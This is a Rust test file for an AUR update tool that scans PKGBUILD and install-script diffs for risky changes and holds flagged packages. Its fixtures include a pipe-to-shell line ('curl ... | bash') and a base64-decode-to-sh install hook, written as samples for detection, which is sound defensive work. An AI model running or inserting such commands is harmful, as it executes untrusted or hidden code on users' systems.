use std::cell::RefCell;
use std::collections::BTreeMap;

use crate::compat::{Facts, check};
use crate::parse::Update;
use crate::plan::{Action, Options, Todo, plan};
use crate::probe::Probe;
use crate::recipe_review::*;
use crate::recipe_scan::Severity;
use crate::stage::Stage;

fn up(name: &str, old: &str, new: &str) -> Update {
    Update { name: name.into(), old: old.into(), new: new.into() }
}

fn review(base: &str, findings: Vec<Hit>) -> Review {
    Review { base: base.into(), names: vec![base.into()], commit: "c2".into(), findings, ..Default::default() }
}

fn danger() -> Hit {
    Hit {
        file: "PKGBUILD".into(),
        line: 12,
        id: "pipe-to-shell".into(),
        severity: Severity::Danger,
        text: "Downloads and runs a script directly.".into(),
        snippet: "curl -s https://x.sh | bash".into(),
    }
}

#[test]
fn srcinfo_versions_read_as_pacman_prints_them() {
    let s = "pkgbase = foo\n\tpkgdesc = x\n\tpkgver = 1.2.3\n\tpkgrel = 2\n";
    assert_eq!(srcinfo_version(s).as_deref(), Some("1.2.3-2"));
    let e = "pkgbase = foo\n\tpkgver = 1.0\n\tpkgrel = 1\n\tepoch = 3\n";
    assert_eq!(srcinfo_version(e).as_deref(), Some("3:1.0-1"));
    assert_eq!(srcinfo_version("pkgbase = foo\n"), None);
}

#[test]
fn only_added_lines_count_with_their_new_line_numbers() {
    let diff = "diff --git a/PKGBUILD b/PKGBUILD\nindex 1..2 100644\n--- a/PKGBUILD\n+++ b/PKGBUILD\n\
@@ -10,3 +10,4 @@ build() {\n   cd foo\n-  sudo make old\n+  make\n+  curl -s https://x.sh | bash\n   make check\n\
diff --git a/foo.install b/foo.install\n--- /dev/null\n+++ b/foo.install\n@@ -0,0 +1,2 @@\n+post_install() {\n+  echo aGk= | base64 -d | sh\n";
    let hits = added_hits(diff);
    let got: Vec<(&str, usize, &str)> = hits
        .iter()
        .filter(|h| h.severity == Severity::Danger)
        .map(|h| (h.file.as_str(), h.line, h.id.as_str()))
        .collect();
    // The removed `sudo` line is not news; the added pipe and decode are.
    assert_eq!(got, [("PKGBUILD", 12, "pipe-to-shell"), ("foo.install", 2, "obfuscation")]);
}

#[test]
fn a_risky_change_is_held_for_every_package_of_its_recipe() {
    let (a, b) = (up("xzram", "1-1", "2-1"), up("xzram-gui", "1-1", "2-1"));
    let saved = RefCell::new(vec![]);
    let out =
        decide(vec![("xzram".into(), vec![&a, &b], Ok(review("xzram", vec![danger()])))], &BTreeMap::new(), |r| {
            saved.borrow_mut().push(r.base.clone())
        });
    assert_eq!(out.flagged.keys().collect::<Vec<_>>(), ["xzram", "xzram-gui"]);
    assert!(out.flagged["xzram"].contains("PKGBUILD line 12"), "{}", out.flagged["xzram"]);
    assert!(out.flagged["xzram"].contains("bindle review xzram"));
    assert_eq!(*saved.borrow(), ["xzram"]);
}

#[test]
fn an_allowance_covers_that_commit_only() {
    let u = up("foo", "1-1", "2-1");
    let mut allowed = BTreeMap::from([("foo".to_string(), "c2".to_string())]);
    let out = decide(vec![("foo".into(), vec![&u], Ok(review("foo", vec![danger()])))], &allowed, |_| {});
    assert!(out.flagged.is_empty());
    assert!(out.notes[0].contains("you let this recipe change through"));
    allowed.insert("foo".into(), "c1".into());
    let out = decide(vec![("foo".into(), vec![&u], Ok(review("foo", vec![danger()])))], &allowed, |_| {});
    assert!(out.flagged.contains_key("foo"));
}

#[test]
fn warnings_and_failed_reviews_hold_nothing() {
    let (u, v, w) = (up("foo", "1-1", "2-1"), up("bar", "1-1", "2-1"), up("baz", "1-1", "2-1"));
    let warn = Hit { severity: Severity::Warn, text: "Downloads over plain HTTP.".into(), ..danger() };
    let out = decide(
        vec![
            ("foo".into(), vec![&u], Ok(Review { from: Some("c1".into()), ..review("foo", vec![warn]) })),
            ("bar".into(), vec![&v], Err("the AUR didn't answer".into())),
            ("baz".into(), vec![&w], Ok(review("baz", vec![]))),
        ],
        &BTreeMap::new(),
        |_| {},
    );
    assert!(out.flagged.is_empty());
    assert_eq!(out.notes.len(), 2, "{:?}", out.notes);
}

#[test]
fn a_held_recipe_holds_the_partner_that_needs_it() {
    use crate::compat::Pkg;
    use crate::vercmp::Dep;
    let needs = |d: &str| Pkg { version: "2-1".into(), depends: vec![Dep::parse(d).unwrap()], ..Default::default() };
    let mut f = Facts::default();
    f.installed.insert("oysterav".into(), Pkg { version: "1-1".into(), ..Default::default() });
    f.installed.insert("hauler".into(), Pkg { version: "1-1".into(), ..Default::default() });
    f.candidates.insert("oysterav".into(), Pkg { version: "2-1".into(), ..Default::default() });
    f.candidates.insert("hauler".into(), needs("oysterav>=2"));
    f.flagged.insert("oysterav".into(), "needs a look".into());
    let v = check(&f, &[up("oysterav", "1-1", "2-1"), up("hauler", "1-1", "2-1")]);
    let held: Vec<&str> = v.held.iter().map(|h| h.name.as_str()).collect();
    assert_eq!(held, ["oysterav", "hauler"]);
}

#[test]
fn the_aur_run_leaves_a_held_update_out_and_says_why() {
    let mut aur_compat = Facts::default();
    aur_compat.flagged.insert("foo".into(), "foo's new recipe needs a look".into());
    aur_compat.review_notes.push("bar's recipe change: Downloads over plain HTTP.".into());
    let aur = Ok(vec![up("foo", "1-1", "2-1"), up("bar", "1-1", "2-1")]);
    let p = Probe { aur_helper: Some("paru".into()), aur, aur_compat, ..Default::default() };
    let pl =
        plan(&p, &Options { yes: true, ..Default::default() }).into_iter().find(|pl| pl.stage == Stage::Aur).unwrap();
    let Todo::Run(actions) = &pl.todo else { panic!("{:?}", pl.todo) };
    let Action::UserElevated(argv) = &actions[0] else { panic!("{actions:?}") };
    assert!(argv.ends_with(&["--ignore".to_string(), "foo".to_string()]), "{argv:?}");
    assert_eq!(pl.packages, ["bar"]);
    assert!(pl.summary.ends_with("1 held for a look at the recipe (`bindle review`)"), "{}", pl.summary);
    assert!(pl.details.iter().any(|d| d == "held back: foo's new recipe needs a look"), "{:?}", pl.details);
    assert!(pl.details.iter().any(|d| d.contains("plain HTTP")), "{:?}", pl.details);
}

/// A recipe repository like the AUR's: one commit per version.
mod with_git {
    use super::*;
    use std::path::Path;
    use std::process::Command;

    fn git(dir: &Path, args: &[&str]) {
        let ok = Command::new("git")
            .arg("-C")
            .arg(dir)
            .args(["-c", "user.name=t", "-c", "user.email=t@t", "-c", "commit.gpgsign=false"])
            .args(args)
            .status()
            .unwrap()
            .success();
        assert!(ok, "git {args:?}");
    }

    fn commit(dir: &Path, ver: &str, pkgbuild: &str) {
        std::fs::write(dir.join("PKGBUILD"), pkgbuild).unwrap();
        std::fs::write(dir.join(".SRCINFO"), format!("pkgbase = foo\n\tpkgver = {ver}\n\tpkgrel = 1\n")).unwrap();
        git(dir, &["add", "-A"]);
        git(dir, &["commit", "-qm", ver]);
    }

    #[test]
    fn diffs_the_installed_versions_recipe_against_the_newest() {
        let tmp = std::env::temp_dir().join(format!("bindle-review-{}", std::process::id()));
        let (repo, cache) = (tmp.join("foo"), tmp.join("cache"));
        std::fs::create_dir_all(&repo).unwrap();
        git(&repo, &["init", "-q", "-b", "master"]);
        let clean = "pkgname=foo\nbuild() {\n  make\n}\n";
        commit(&repo, "1", "pkgname=foo\nbuild() {\n  sudo make\n}\n");
        commit(&repo, "2", clean);
        let url = repo.to_string_lossy().into_owned();
        let u = up("foo", "2-1", "3-1");
        // Nothing new yet: the installed recipe is the newest.
        let r = review_from(&cache, "foo", &[&u], &url).unwrap();
        assert!(r.from.is_some() && r.findings.is_empty(), "{r:?}");
        // 3 adds a pipe to a shell; 1's old `sudo` is not news.
        commit(&repo, "3", "pkgname=foo\nbuild() {\n  make\n  curl -s https://x.sh | bash\n}\n");
        let r = review_from(&cache, "foo", &[&u], &url).unwrap();
        assert!(r.risky(), "{r:?}");
        let ids: Vec<&str> =
            r.findings.iter().filter(|h| h.severity == Severity::Danger).map(|h| h.id.as_str()).collect();
        assert_eq!(ids, ["pipe-to-shell"]);
        assert_eq!(r.findings[0].line, 4);
        assert!(r.diff.contains("+  curl -s https://x.sh | bash"));
        // An installed version the history lacks: the whole recipe is scanned.
        let lost = up("foo", "0.9-1", "3-1");
        let r = review_from(&cache, "foo", &[&lost], &url).unwrap();
        assert!(r.from.is_none() && r.risky() && r.diff.is_empty(), "{r:?}");
        let _ = std::fs::remove_dir_all(&tmp);
    }
}
